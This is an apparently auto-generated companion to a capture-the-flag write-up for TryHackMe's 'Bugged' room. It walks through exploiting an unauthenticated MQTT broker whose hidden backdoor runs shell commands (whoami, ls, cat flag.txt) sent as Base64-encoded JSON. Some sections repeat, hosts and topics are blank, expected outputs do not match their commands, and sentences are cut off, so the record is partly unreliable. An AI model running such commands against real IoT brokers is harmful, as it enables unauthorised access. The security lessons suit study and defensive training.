# Bugged

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-393361505471B7C7`
> Repository: aryan22234/CTF-Writeups
> Original path: Bugged CTF - TryHackMe.md
> Source: https://github.com/aryan22234/CTF-Writeups/blob/0534f19648b4499ddfb17d326340a98edc447164/Bugged%20CTF%20-%20TryHackMe.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Bugged is a TryHackMe room focused on IoT security — specifically the exploitation of an improperly secured MQTT broker. Port scanning reveals a single exposed service: Mosquitto 2.0.14 on port 1883. Anonymous subscription to the broker's topics surfaces an unusual hidden topic containing a Base64-encoded JSON configuration, which reveals the communication channels and supported commands of a remote command execution backdoor built on top of the MQTT protocol. Constructing the correct payload format and publishing to the right topic results in unauthenticated RCE, which is used to directly retrieve the flag.

## Concept

Bugged is a TryHackMe room focused on IoT security — specifically the exploitation of an improperly secured MQTT broker. Port scanning reveals a single exposed service: Mosquitto 2.0.14 on port 1883. Anonymous subscription to the broker's topics surfaces an unusual hidden topic containing a Base64-encoded JSON configuration, which reveals the communication channels and supported commands of a remote command execution backdoor built on top of the MQTT protocol. Constructing the correct payload format and publishing to the right topic results in unauthenticated RCE, which is used to directly retrieve the flag.

## Objective

Reproduce the documented solution for Bugged and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port Scanning
- MQTT Enumeration — Topic Discovery
- Hidden Configuration — Base64 Encoded Payload
- Hidden Configuration — Base64 Encoded Payload (command 2)

## Tools

nmap, file

## Phases

### recon: Port Scanning

An initial nmap service scan of the target revealed a single open port: Key Finding: Port 1883 is the standard port for the MQTT protocol (Message Queuing Telemetry Transport) — a lightweight messaging protocol widely used in IoT environments. The exposed service was running Eclipse Mosquitto version 2.0.14, an open-source MQTT broker.

**Expected:** PORT     STATE SERVICE
1883/tcp open  mosquitto 2.0.14

### recon: MQTT Enumeration — Topic Discovery

Nmap's built-in MQTT subscription script was used to enumerate the broker and retrieve retained messages across all accessible topics: The broker permitted anonymous subscriptions, and a variety of IoT device topics were returned along with their latest retained payloads: The broker also exposed $SYS topics containing internal broker statistics, including its version, uptime, and connected client count. Key Finding: Anonymous clients could subscribe to MQTT topics and retrieve device information

```bash
nmap -p 1883 --script mqtt-subscribe
```

**Expected:** returned along with their latest retained payloads: The broker also exposed $SYS topics containing internal broker statistics, including its version, uptime, and connected client count.

### analysis: Hidden Configuration — Base64 Encoded Payload

During further enumeration, one topic stood out due to its non-descriptive, randomised name: Its payload appeared to contain Base64-encoded data rather than a human-readable value. It was decoded using: The decoded output was a JSON object: Key Finding: This configuration revealed four critical pieces of information — a unique backdoor ID, three supported commands (HELP, CMD, SYS), a publication topic for outgoing messages, and a subscription topic for incoming commands.

```bash
echo '' | base64 -d
```

**Expected:** yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config

### analysis: Hidden Configuration — Base64 Encoded Payload (command 2)

During further enumeration, one topic stood out due to its non-descriptive, randomised name: Its payload appeared to contain Base64-encoded data rather than a human-readable value. It was decoded using: The decoded output was a JSON object: Key Finding: This configuration revealed four critical pieces of information — a unique backdoor ID, three supported commands (HELP, CMD, SYS), a publication topic for outgoing messages, and a subscription topic for incoming commands.

Documented artifact:
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": [
    "HELP",
    "CMD",
    "SYS"
  ],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}

**Expected:** yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config

### analysis: Understanding the Communication Model

The pub_topic and sub_topic fields must be interpreted from the device's perspective: sub_topic — the device subscribes here; we publish commands to this topic. pub_topic — the device publishes responses here; we subscribe to this topic to read them. Two terminal sessions were established to interact with the device. Terminal 1 — Subscribe to responses: Terminal 2 — Publish commands: The initial attempt returned: Key Observation: The device was receiving messages but expected a specific payload

```bash
mosquitto_sub -h  -p 1883 -t '' -v
```

**Expected:** Invalid message format.

### analysis: Understanding the Communication Model (command 2)

The pub_topic and sub_topic fields must be interpreted from the device's perspective: sub_topic — the device subscribes here; we publish commands to this topic. pub_topic — the device publishes responses here; we subscribe to this topic to read them. Two terminal sessions were established to interact with the device. Terminal 1 — Subscribe to responses: Terminal 2 — Publish commands: The initial attempt returned: Key Observation: The device was receiving messages but expected a specific payload

```bash
mosquitto_pub -h  -p 1883 -t '' -m 'HELP'
```

**Expected:** Invalid message format.

### analysis: Identifying the Command Format

The device returned its expected message structure when prompted: It also returned descriptions of the three supported commands: Key Finding: The CMD command accepted a shell command via the arg field and executed it on the target system — a direct Remote Code Execution interface exposed over MQTT with no authentication. The correct payload format required constructing a JSON object with the device's id, the desired cmd, and an arg, then Base64-encoding the entire JSON string before publishing i

Documented artifact:
Base64({
    "id": "",
    "cmd": "",
    "arg": ""
})

### analysis: Remote Code Execution via CMD

With the payload format understood, the SYS command was used first to confirm the target environment: The device responded on the pub_topic: This identified the target as a 64-bit Linux system running kernel 5.15.0-139-generic. CMD was then used to confirm execution context: The device returned: Key Observation: Commands were executing under the Linux account challenge rather than root. Remote code execution through the MQTT backdoor was confirmed.

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"SYS","arg":""}' | base64 | tr -d '\n' | xargs -I{} mosquitto_pub -h  -p 1883 -t '' -m {}
```

**Expected:** Linux x64 5.15.0-139-generic
...
challenge

### analysis: Remote Code Execution via CMD (command 2)

With the payload format understood, the SYS command was used first to confirm the target environment: The device responded on the pub_topic: This identified the target as a 64-bit Linux system running kernel 5.15.0-139-generic. CMD was then used to confirm execution context: The device returned: Key Observation: Commands were executing under the Linux account challenge rather than root. Remote code execution through the MQTT backdoor was confirmed.

```bash
echo '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"whoami"}' | base64 | tr -d '\n' | xargs -I{} mosquitto_pub -h  -p 1883 -t '' -m {}
```

**Expected:** Linux x64 5.15.0-139-generic
...
challenge

### flag_recovery: Flag Retrieval

Rather than establishing a reverse shell — which was unnecessary given the working RCE interface — the flag was retrieved directly via the existing CMD command channel. The current directory was first enumerated: The flag file was identified in the directory listing. Its contents were then read: The flag was returned in the response on the pub_topic, completing the room. Key Observation: Avoiding an unnecessary reverse shell reduces operational complexity and noise. When a functional command exe

```bash
# Payload: {"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"ls -la"}
```

**Expected:** returned in the response on the pub_topic, completing the room.

### flag_recovery: Flag Retrieval (command 2)

Rather than establishing a reverse shell — which was unnecessary given the working RCE interface — the flag was retrieved directly via the existing CMD command channel. The current directory was first enumerated: The flag file was identified in the directory listing. Its contents were then read: The flag was returned in the response on the pub_topic, completing the room. Key Observation: Avoiding an unnecessary reverse shell reduces operational complexity and noise. When a functional command exe

```bash
# Payload: {"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d","cmd":"CMD","arg":"cat flag.txt"}
```

**Expected:** returned in the response on the pub_topic, completing the room.

## Lessons Learned

- MQTT brokers should never permit unauthenticated subscriptions in production environments.
- Non-guessable topic names (randomised paths) are not a substitute for proper access control — if the broker allows wildcard subscriptions, all topics are exposed regardless.
- Retained messages persist on the broker indefinitely — sensitive configuration data left as a retained payload is permanently accessible to any subscriber who connects.
- Unusual topic payloads should be treated as potentially encoded data. Base64 is a common encoding in IoT firmware configurations and is trivially reversible.
- JSON payloads in MQTT topics frequently reveal device identifiers, communication channels, and command interfaces.
- A command execution interface exposed over MQTT without authentication is functionally equivalent to an unauthenticated shell.
- Establishing a reverse shell is unnecessary when an existing RCE channel is already functional — working with available access reduces complexity.
- Confirming the execution user (whoami) before further action is good practice — it establishes the privilege level and informs what is achievable without further escalation.

## Source

- Repository: `aryan22234/CTF-Writeups`
- Path: `Bugged CTF - TryHackMe.md`
- Commit: `0534f19648b4499ddfb17d326340a98edc447164`
- URL: https://github.com/aryan22234/CTF-Writeups/blob/0534f19648b4499ddfb17d326340a98edc447164/Bugged%20CTF%20-%20TryHackMe.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
